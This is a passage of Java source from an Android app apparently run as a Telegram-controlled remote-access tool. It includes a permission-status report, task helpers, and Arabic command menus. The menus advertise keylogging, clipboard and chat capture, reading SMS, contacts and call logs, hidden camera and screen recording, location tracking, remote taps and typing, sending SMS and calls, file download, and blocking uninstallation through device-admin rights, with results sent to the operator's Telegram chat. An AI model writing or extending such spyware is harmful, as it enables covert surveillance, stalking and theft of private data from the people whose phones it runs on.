            sb.append(granted(c, "android.permission.READ_MEDIA_VIDEO") ? "✅ الفيديو\n" : "⛔ الفيديو\n");
            sb.append(granted(c, "android.permission.READ_MEDIA_AUDIO") ? "✅ الصوتيات\n" : "⛔ الصوتيات\n");
            if (sdk >= 34) {
                sb.append(granted(c, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED")
                        ? "⚠️ وصول جزئي للصور والفيديو (بعض العناصر فقط)\n" : "");
            }
        } else {
            sb.append(granted(c, android.Manifest.permission.READ_EXTERNAL_STORAGE)
                    ? "✅ قراءة التخزين\n" : "⛔ قراءة التخزين\n");
        }
        sb.append(sdk < 30 || android.os.Environment.isExternalStorageManager()
                ? "✅ كل الملفات\n" : "⛔ كل الملفات\n");
        sb.append(ScreenCaptureService.isEnabledInSettings(c)
                ? "✅ إمكانية الوصول (لقطة الشاشة)\n" : "⛔ إمكانية الوصول (لقطة الشاشة)\n");
        sb.append(ScreenGrab.isArmed()
                ? "✅ بديل تصوير الشاشة مفعّل\n" : "⚪ بديل تصوير الشاشة غير مفعّل\n");
        sb.append(NotificationMonitorService.isEnabled(c)
                ? "✅ الوصول للإشعارات\n" : "⛔ الوصول للإشعارات\n");
        sb.append(AppLock.hasUsageAccess(c)
                ? "✅ إحصاءات الاستخدام\n" : "⛔ إحصاءات الاستخدام\n");
        sb.append(granted(c, android.Manifest.permission.READ_CONTACTS) ? "✅ جهات الاتصال\n" : "⛔ جهات الاتصال\n");
        sb.append(granted(c, android.Manifest.permission.READ_SMS) ? "✅ الرسائل\n" : "⛔ الرسائل\n");
        sb.append(granted(c, android.Manifest.permission.READ_CALL_LOG) ? "✅ سجل المكالمات\n" : "⛔ سجل المكالمات\n");
        return sb.toString();
    }

    /* -------------------------------- helpers ------------------------------ */

    private interface Action {
        boolean run() throws Exception;
    }

    /** takes the task slot; call it while holding {@link #lock} */
    private void beginTask(String name) {
        currentTask = name;
        taskStartedAt = name == null ? 0 : System.currentTimeMillis();
    }

    /** frees the task slot; call it while holding {@link #lock} */
    private void endTask() {
        currentTask = null;
        taskStartedAt = 0;
    }

    /**
     * A flow that dies without reaching its finally would leave the task slot taken
     * for ever, and every later command would be answered with "wait" - a bot that
     * looks dead while it is only stuck. So a slot older than {@link #STUCK_TASK_MS}
     * is released here, out loud, instead of blocking the chat for ever.
     */
    private void releaseStuckTask(Context c, Settings s) {
        if (currentTask == null || taskStartedAt <= 0) return;
        long age = System.currentTimeMillis() - taskStartedAt;
        if (age < STUCK_TASK_MS) return;
        String stuck = currentTask;
        endTask();
        try {
            Telegram.sendMessage(s, "\u267b\ufe0f <b>تم تحرير مهمة عالقة</b>\n" + Ui.SEP
                    + "\n\u2022 المهمة: <b>" + esc(stuck) + "</b>"
                    + "\n\u2022 المدة: <b>" + minutesText(age) + "</b> بلا انتهاء"
                    + "\n" + Ui.note("أمرك الحالي يُنفّذ الآن. المهمة العالقة أُلغيت من الحلقة فقط."));
        } catch (Throwable ignored) {
        }
        if (c != null) PermissionLog.add(c, "تحرير مهمة عالقة: " + stuck);
    }

    /** Arabic counts: 3 to 10 take the plural, everything else the singular */
    private static String minutesText(long millis) {
        long n = Math.max(1, millis / 60000L);
        return n + (n >= 3 && n <= 10 ? " دقائق" : " دقيقة");
    }

    private void run(Context c, String taskName, Action action) {
        synchronized (lock) {
            releaseStuckTask(c, new Settings(c));
            if (currentTask != null) {
                Telegram.sendMessage(new Settings(c), "⏳ <b>هناك أمر قيد التنفيذ الآن:</b> "
                        + esc(currentTask) + "\n<i>سيبدأ أمرك بعد انتهائه مباشرة.</i>");
                return;
            }
            beginTask(taskName);
        }
        Settings runSettings = new Settings(c);
        BotUi.beginFlow(runSettings);
        BotUi.note(runSettings, "⏳ <b>" + esc(taskName) + "</b>\n" + Ui.SEP
                + "\n" + Ui.kvMono("الوقت", DataExtractor.formatDate(System.currentTimeMillis()))
                + "\n" + Ui.note("الناتج في الرسالة التالية"));
        try {
            action.run();
        } catch (Throwable e) {
            Telegram.sendMessage(new Settings(c), "❌ خطأ أثناء " + esc(taskName) + ": " + esc(describe(e)));
        } finally {
            synchronized (lock) {
                endTask();
            }
        }
    }

    private int registerPath(String path) {
        for (Map.Entry<Integer, String> e : pathIds.entrySet()) {
            if (e.getValue().equals(path)) return e.getKey();
        }
        int id = nextPathId++;
        pathIds.put(id, path);
        if (pathIds.size() > 500) pathIds.clear();
        return id;
    }

    private static boolean eq(String value, String... options) {
        for (String o : options) if (value.equals(o)) return true;
        return false;
    }

    private static String arg(String raw) {
        int space = raw.indexOf(' ');
        return space < 0 ? "" : raw.substring(space + 1).trim();
    }

    private static int extractCount(String lower, int def) {
        StringBuilder digits = new StringBuilder();
        for (int i = lower.length() - 1; i >= 0; i--) {
            char ch = lower.charAt(i);
            if (Character.isDigit(ch)) digits.insert(0, ch);
            else if (digits.length() > 0) break;
        }
        if (digits.length() == 0) return def;
        try {
            return Integer.parseInt(digits.toString());
        } catch (Exception e) {
            return def;
        }
    }

    private static String safeName(String original, String fallback) {
        if (original == null || original.trim().isEmpty()) return fallback;
        return original.replaceAll("[^A-Za-z0-9._-]", "_");
    }

    private static String join(List<String> list) {
        StringBuilder sb = new StringBuilder();
        for (String v : list) {
            if (sb.length() > 0) sb.append(", ");
            sb.append(v);
        }
        return sb.toString();
    }

    /* ==================== 1.68: shared cards and parsers ==================== */

    /** The whole new set in one card, so the owner can find every command. */
    private void sendFeatures(Settings s) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("🆕 <b>مميزات 1.69</b>\n").append(Ui.SEP).append('\n');
        sb.append("\n<b>🔐 الصلاحيات — الجديد</b> — /perms");
        sb.append("\n• مدير الجهاز بقى <b>داخل صفحة الصلاحيات</b> كخطوة أولى: الشاشة بتفتح شاشة النظام، "
                + "بتتحقق من التفعيل، وبتسجّل السياسات الفعّالة، وبتعيد المحاولة لو انرفض.");
        sb.append("\n• ومعاه بنفس المشوار: إعفاء البطارية · الوصول لكل الملفات · تعديل إعدادات النظام "
                + "· تثبيت تطبيقات.");
        sb.append("\n\n<b>📡 الاتصالات</b> — /comms");
        sb.append("\n• <code>/send_sms الرقم النص</code> · <code>/call الرقم</code> · <code>/addcontact الاسم | الرقم</code>");
        sb.append("\n• <code>/blocknum</code> · <code>/unblocknum</code> · <code>/ringtones</code> · <code>/ringtone صامت</code>");
        sb.append("\n• <code>/vol media 70</code> · <code>/volup</code> · <code>/voldown</code> · <code>/mute</code>");
        sb.append("\n\n<b>🚨 تنبيهات التطبيقات</b> — /app_alerts");
        sb.append("\n• تثبيت تطبيق جديد · إزالة تطبيق · تغيير الشريحة · محاولة فتح قفل فاشلة + صورة · إعادة تشغيل.");
        sb.append("\n• <code>/install_alerts on|off</code> · <code>/uninstall_alerts on|off</code> · <code>/apps_new</code>");
        sb.append("\n\n<b>📖 كل الأوامر بالعربية</b> — /commands");
        sb.append("\n• قائمة كاملة مقسّمة بأقسام، وكل قسم بأزراره.");
        sb.append("\n\n<b>الأساسيات</b>");
        sb.append("\n• حماية: /security · /admin · /uninstall_lock · /locknow");
        sb.append("\n• مراقبة: /keylog · /keys · /clip · /chats");
        sb.append("\n• تحكم: /screen_info · /tap · /swipe · /type · /apps_ui");
        sb.append("\n• موقع: /location · /track_on · /track_off");
        sb.append("\n• جدولة واحتياطي: /cron · /targets · /fallback");
        sb.append("\n").append(Ui.note("كل ميزة ليها بطاقة تفاصيل — ابعت الأمر لوحده."));
        Telegram.sendMessage(s, sb.toString());
    }

    /** Everything after the command word itself. */
    private static String afterCommand(String raw) {
        if (raw == null) return "";
        String t = raw.trim();
        int sp = t.indexOf(' ');
        return sp < 0 ? "" : t.substring(sp + 1).trim();
    }

    /** Feature 8: the communications card, one button per action. */
    private void sendComms(Context c, Settings s) throws Exception {
        boolean sms = granted(c, android.Manifest.permission.SEND_SMS);
        boolean call = granted(c, android.Manifest.permission.CALL_PHONE);
        boolean contacts = granted(c, android.Manifest.permission.WRITE_CONTACTS);
        StringBuilder sb = new StringBuilder();
        sb.append("📡 <b>الاتصالات</b>\n").append(Ui.SEP);
        sb.append("\n• إرسال رسائل: ").append(sms ? "جاهز ✅" : "محتاج صلاحية ⛔");
        sb.append("\n• إجراء مكالمات: ").append(call ? "جاهز ✅" : "محتاج صلاحية ⛔");
        sb.append("\n• إضافة جهات اتصال: ").append(contacts ? "جاهز ✅" : "محتاج صلاحية ⛔");
        sb.append("\n• الأرقام المحظورة داخل التطبيق: <b>").append(Telecom.blockedCard(c).contains("لا أرقام") ? "0" : "موجودة").append("</b>");
        sb.append("\n\n<b>الأوامر</b>");
        sb.append("\n• <code>/send_sms 01000000000 النص</code>");
        sb.append("\n• <code>/call 01000000000</code>");
        sb.append("\n• <code>/addcontact الاسم | الرقم</code>");
        sb.append("\n• <code>/blocknum الرقم</code> · <code>/unblocknum الرقم</code>");
        sb.append("\n• <code>/ringtones</code> · <code>/ringtone 2</code> · <code>/ringtone صامت</code>");
        sb.append("\n• <code>/vol media 70</code> · <code>/volup</code> · <code>/voldown</code> · <code>/mute</code>");
        sb.append("\n").append(Ui.note("الأزرار تحت تنفّذ نفس الأوامر بدون كتابة."));
        Telegram.sendMessage(s, sb.toString(), Telegram.commsKeyboard());
    }

    /** The whole command list in Arabic, grouped, so nothing has to be remembered. */
    private String commandList(Context c) {
        StringBuilder sb = new StringBuilder();
        sb.append("📖 <b>قائمة الأوامر بالعربية</b>\n").append(Ui.SEP);
        sb.append("\n<b>📱 الجهاز والتشخيص</b>");
        sb.append("\n<code>/info</code> · <code>/battery</code> · <code>/storage</code> · <code>/network</code>"
                + " · <code>/sysinfo</code> · <code>/screen</code> · <code>/volume</code> · <code>/apkcard</code>");
        sb.append("\n\n<b>📸 الكاميرا والوسائط</b>");
        sb.append("\n<code>/cam_front</code> · <code>/cam_back</code> · <code>/photo</code> · <code>/screen</code>"
                + " · <code>/record 30</code> · <code>/screenvid 30</code> · <code>/photos 10</code> · <code>/videos 3</code>");
        sb.append("\n\n<b>💾 البيانات</b>");
        sb.append("\n<code>/contacts</code> · <code>/sms</code> · <code>/calls</code> · <code>/apps</code> · <code>/all</code>");
        sb.append("\n\n<b>🗂 الملفات</b>");
        sb.append("\n<code>/files</code> · <code>/ls مسار</code> · <code>/get مسار</code> · <code>/dir مسار</code>"
                + " · <code>/download مسار</code> · <code>/rename</code>");
        sb.append("\n\n<b>📡 الاتصالات</b>");
        sb.append("\n<code>/send_sms الرقم النص</code> · <code>/call الرقم</code>"
                + " · <code>/addcontact الاسم | الرقم</code> · <code>/blocknum</code> · <code>/unblocknum</code>"
                + " · <code>/ringtones</code> · <code>/ringtone صامت</code> · <code>/vol media 70</code>");
        sb.append("\n\n<b>🎛 التحكم عن بعد</b>");
        sb.append("\n<code>/tap x y</code> · <code>/long x y</code> · <code>/swipe x1 y1 x2 y2</code>"
                + " · <code>/type نص</code> · <code>/back</code> · <code>/home</code> · <code>/recents</code>"
                + " · <code>/open الحزمة</code>");
        sb.append("\n\n<b>🛡️ الأمان والصلاحيات</b>");
        sb.append("\n<code>/security</code> · <code>/admin</code> · <code>/admin_off</code>"
                + " · <code>/uninstall_lock on|off</code> · <code>/locknow</code> · <code>/perms</code>");
        sb.append("\n\n<b>🚨 التنبيهات</b>");
        sb.append("\n<code>/alerts</code> · <code>/app_alerts on|off</code> · <code>/install_alerts on|off</code>"
                + " · <code>/uninstall_alerts on|off</code> · <code>/apps_new</code>");
        sb.append("\n\n<b>🕵️ المراقبة</b>");
        sb.append("\n<code>/keylog</code> · <code>/keys</code> · <code>/clip</code> · <code>/chats</code>"
                + " · <code>/notif_on</code> · <code>/notif_off</code>");
        sb.append("\n\n<b>📍 الموقع</b>");
        sb.append("\n<code>/location</code> · <code>/track_on</code> · <code>/track_off</code> · <code>/track</code>");
        sb.append("\n\n<b>🛰️ الاحتياطي والجدولة</b>");
        sb.append("\n<code>/targets</code> · <code>/cron</code> · <code>/fallback</code> · <code>/status</code>");
        sb.append("\n").append(Ui.note("كل أمر بيشتغل بأزراره كمان — افتح القسم من لوحة التحكم."));
        return sb.toString();
    }

    /** The security card: what is on, what is not, and why. */
    private void sendSecurity(Context c, Settings s) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("🛡️ <b>الأمان والحماية</b>\n").append(Ui.SEP).append('\n');
        sb.append("\n• مدير الجهاز: ").append(DeviceGuard.isActive(c) ? "مفعّل ✅" : "غير مفعّل ⛔");
        boolean blocked = false;
        try {
            blocked = DeviceGuard.canBlockUninstall(c);
        } catch (Throwable ignored) {
        }
        sb.append("\n• حظر إلغاء التثبيت بالنظام: ").append(blocked ? "مفعّل ✅" : "غير متاح على هذا التثبيت");
        sb.append("\n• حماية شاشة إلغاء التثبيت: ").append(s.uninstallLock() ? "مفتوحة ✅" : "مغلقة");
        sb.append("\n• خدمة إمكانية الوصول: ").append(ScreenCaptureService.isActive() ? "متصلة ✅" : "غير متصلة ⛔");
        sb.append("\n• تشفير التوكن: ").append(Secure.status(c));
        sb.append("\n• محاولات فتح فاشلة مسجلة: <b>").append(s.wrongAttempts()).append("</b>");
        sb.append("\n• تنبيه الشريحة: ").append(s.simAlertEnabled() ? "مفتوح ✅" : "مغلق");
        sb.append("\n• صورة عند محاولة الفتح: ").append(s.selfieOnWrong() ? "مفتوحة ✅" : "مغلقة");
        sb.append("\n").append(Ui.note("للتفعيل: /admin — ولإيقاف الحظر: /uninstall_lock off"));
        Telegram.sendMessage(s, sb.toString());
    }

    /** Parses N integers out of a command argument; null when the shape is wrong. */
    private static int[] ints(String raw, int count) {
        if (raw == null || raw.trim().isEmpty()) return null;
        String cleaned = raw.replace(',', ' ').replace('،', ' ').trim();
        String[] parts = cleaned.split("\\s+");
        if (parts.length < count) return null;
        int[] out = new int[count];
        for (int i = 0; i < count; i++) {
            try {
                out[i] = Integer.parseInt(parts[i].trim());
            } catch (Exception e) {
                return null;
            }
        }
        return out;
    }

    /** whole file, or null when it cannot be read (permission/wrong path) */
    private static byte[] readAll(File f) {
        java.io.FileInputStream in = null;
        try {
            in = new java.io.FileInputStream(f);
            byte[] data = new byte[(int) f.length()];
            int off = 0;
            while (off < data.length) {
                int n = in.read(data, off, data.length - off);
                if (n <= 0) break;
                off += n;
            }
            if (off != data.length) {
                byte[] cut = new byte[off];
                System.arraycopy(data, 0, cut, 0, off);
                return cut;
            }
            return data;
        } catch (Throwable t) {
            return null;
        } finally {
            try {
                if (in != null) in.close();
            } catch (Throwable ignored) {
            }
        }
    }

    static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }
}
